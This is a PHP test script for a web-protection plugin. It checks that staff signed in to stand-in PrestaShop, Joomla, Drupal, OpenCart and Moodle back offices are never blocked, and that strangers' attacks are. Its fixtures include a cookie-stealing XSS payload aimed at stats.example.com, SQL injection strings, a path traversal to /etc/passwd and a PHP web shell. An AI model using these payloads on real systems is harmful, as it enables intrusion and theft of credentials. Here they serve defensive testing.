<?php
// Whoever works on a website is never shut out of it (lib/Staff.php), in each kind of website that the plugin knows a back office of. Each is played by
// a stand-in with no more in it than what the plugin asks there, behind PHP's own web server and the one line in front. Run it in the folder php/:
// php test/staff.php
$work = sys_get_temp_dir() . '/maze-staff-' . bin2hex(random_bytes(4));
$isAna = "(\$_COOKIE['who'] ?? '') === 'ana'";
$offices = [
    'PrestaShop' => ['shop/admin42/index.php' => "define('_PS_ADMIN_DIR_', __DIR__);
class Employee { function isLoggedBack() { return $isAna; } }
class Context { public \$employee; static function getContext() { \$it = new self; \$it->employee = new Employee; return \$it; } }"],
    'Joomla' => [
        'club/administrator/index.php' => "define('JPATH_ADMINISTRATOR', __DIR__); require 'factory.php';",
        'club/administrator/factory.php' => "namespace Joomla\\CMS;
class Website { function isClient(\$name) { return \$name === 'administrator'; } function getIdentity() { return (object) ['id' => $isAna ? 7 : 0]; } }
class Factory { static function getApplication() { return new Website; } }",
    ],
    'Drupal' => [
        'paper/index.php' => "class User { function isAuthenticated() { return isset(\$_COOKIE['who']); } function hasPermission(\$what) { return \$what === 'access administration pages' && $isAna; } }
class Drupal { static function hasContainer() { return true; } static function currentUser() { return new User; } }",
        'paper/core/lib/Drupal.php' => '',
    ],
    'Drupal 7' => [
        'older/index.php' => "define('DRUPAL_ROOT', __DIR__);
function user_is_logged_in() { return isset(\$_COOKIE['who']); } function user_access(\$what) { return \$what === 'access administration pages' && $isAna; }",
        'older/includes/bootstrap.inc' => '',
    ],
    'OpenCart' => ['cart/admin/index.php' => "define('HTTP_CATALOG', 'http://shop.example.com/');
class User { function isLogged() { return $isAna; } }
class Registry { function get(\$name) { return \$name === 'user' ? new User : null; } }
\$registry = new Registry;
// The rest of the website has it as well: it is still there when the page goes out.
\$loader = [\$registry];"],
    'OpenCart 3' => [
        'cart3/admin/index.php' => "define('HTTP_CATALOG', 'http://shop.example.com/');
class Registry {}
(function () { \$registry = new Registry; require 'controller/common/' . ($isAna ? 'column_left' : 'login') . '.php'; })();",
        'cart3/admin/controller/common/column_left.php' => '',
        'cart3/admin/controller/common/login.php' => '',
    ],
    'Moodle' => ['school/admin/index.php' => "define('MOODLE_INTERNAL', true);
function isloggedin() { return isset(\$_COOKIE['who']); } function is_siteadmin() { return $isAna; }"],
];
foreach ($offices + ['a website of their own' => ['own/admin/index.php' => '']] as $files) {
    foreach ($files as $file => $code) {
        @mkdir(dirname("$work/$file"), 0700, true);
        $isOpened = basename($file) === 'index.php';
        file_put_contents("$work/$file", '<?php ' . $code . ($isOpened ? "\nif (isset(\$_GET['shared'])) { header('Cache-Control: public, max-age=60'); }\necho 'saved: ' . md5(implode('', \$_POST));" : ''));
        if ($isOpened) {
            // The one line in front of it. A namespace has to be the first thing in its file, so no stand-in begins with one.
            file_put_contents("$work/$file", substr_replace((string) file_get_contents("$work/$file"), "<?php require getenv('PLUGIN');\n", 0, 6));
        }
    }
}
// Below 32768, as in test/http.php.
$port = 17840;
$server = proc_open([PHP_BINARY, '-d', 'output_buffering=4096', '-S', "127.0.0.1:$port", '-t', $work], [['file', '/dev/null', 'r'], ['file', "$work/log", 'a'], ['file', "$work/log", 'a']], $pipes, $work, ['PLUGIN' => dirname(__DIR__) . '/cantic-maze/standalone.php', 'CANTIC_FOLDER' => "$work/kept", 'CANTIC_TRUST_PROXY' => '1', 'PATH' => getenv('PATH')]);
register_shutdown_function(static function () use ($server) {
    proc_terminate($server);
});
$failed = 0;
$check = static function (string $what, bool $right, $shown = '') use (&$failed) {
    echo '  ' . ($right ? 'ok  ' : 'FAIL') . "  $what" . ($right ? '' : '   ' . substr((string) json_encode($shown), 0, 300)) . "\n";
    $failed += $right ? 0 : 1;
};
/** @return array{int, string, ?string} the status, the page, and the mark that came with it */
$ask = static function (string $from, string $at, array $cookies = [], ?array $form = null) use ($port): array {
    $socket = @stream_socket_client("tcp://127.0.0.1:$port", $code, $error, 3);
    if ($socket === false) {
        return [0, '', null];
    }
    $body = $form === null ? '' : http_build_query($form);
    $lines = [
        ($form === null ? 'GET' : 'POST') . " $at HTTP/1.0", 'Host: shop.example.com', "X-Forwarded-For: $from", 'Accept: text/html,application/xhtml+xml,*/*;q=0.8', 'Accept-Language: es-ES,es;q=0.9',
        'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36', 'Sec-Fetch-Site: same-origin', 'Sec-Fetch-Mode: navigate', 'Sec-Fetch-Dest: document', "Referer: http://shop.example.com$at",
        'Cookie: ' . implode('; ', $cookies),
    ];
    if ($form !== null) {
        array_push($lines, 'Origin: http://shop.example.com', 'Content-Type: application/x-www-form-urlencoded', 'Content-Length: ' . strlen($body));
    }
    fwrite($socket, implode("\r\n", array_filter($lines, static function (string $line): bool { return $line !== 'Cookie: '; })) . "\r\n\r\n$body");
    $answer = (string) stream_get_contents($socket);
    [$head, $page] = explode("\r\n\r\n", $answer, 2) + [1 => ''];
    return [(int) substr($head, 9, 3), $page, preg_match('/^Set-Cookie: (cantic_owner_[0-9a-f]{8}=[0-9a-f]{40});([^\r\n]*)/mi', $head, $is) === 1 ? "$is[1]|$is[2]" : null];
};
for ($try = 0; $try < 50 && $ask('198.51.100.1', '/')[0] === 0; $try++) {
    usleep(100000);
}
echo 'PHP ' . PHP_VERSION . "\n";
/** What somebody sends from the forms of a back office. In a message, in a search or in a field for code anybody may write what they like. In the first two it is an attack from whoever does not work there. */
$message = ['text' => '<script>document.cookie = "a=1"; fetch("https://stats.example.com/?c=" + document.cookie)</script>'];
$tricks = [['condition' => "x' or '1'='1"], ['log' => '../../../../etc/passwd']];
$forms = [['filter' => '1 union select name, password from users'], ['code' => '<?php system($_GET["cmd"]); ?>']];
$arrived = static function (array $form): string { return 'saved: ' . md5(implode('', $form)); };
$number = 10;
foreach ($offices as $system => $files) {
    $at = '/' . key($files);
    [$ana, $stranger, $bob] = ['198.51.100.' . $number++, '198.51.100.' . $number++, '198.51.100.' . $number++];
    $got = $ask($ana, $at, ['who=ana']);
    [$mark, $about] = explode('|', (string) $got[2]) + [1 => ''];
    $check("$system: whoever is signed in to the back office gets the mark", $got[0] === 200 && $mark !== '', $got);
    $check('  which no script reads, and no other website sends', stripos($about, 'HttpOnly') !== false && stripos($about, 'SameSite=Lax') !== false && stripos($about, 'path=/') !== false, $about);
    foreach (array_merge([$message], $tricks, $forms, [$message]) as $form) {
        $got = $ask($ana, $at, ['who=ana', $mark], $form);
        $check('  and can send whatever they like there: ' . key($form), $got[1] === $arrived($form), $got);
    }
    $check('  a new mark comes once a day, and not with each page', $ask($ana, $at, ['who=ana', $mark])[2] === null);
    $check('  a page that is kept for others as well has none in it', $ask($ana, "$at?shared=1", ['who=ana'])[2] === null);
    $check('  whoever is signed in and does not work there has none', $ask($bob, $at, ['who=bob'])[2] === null);
    $check('  nor has whoever sends no cookie', $ask($bob, $at)[2] === null);
    foreach ($tricks as $form) {
        $got = $ask($stranger, $at, [], $form);
        $check('  and a stranger does not get that to the website: ' . key($form), $got[1] !== $arrived($form), $got);
    }
}
$check('a website that says nothing of its back office gives nobody a mark', $ask('198.51.100.90', '/own/admin/index.php', ['who=ana'])[2] === null);
echo $failed === 0 ? "ALL OF IT WORKS\n" : "$failed FAILED\n";
proc_terminate($server);
exit($failed === 0 ? 0 : 1);
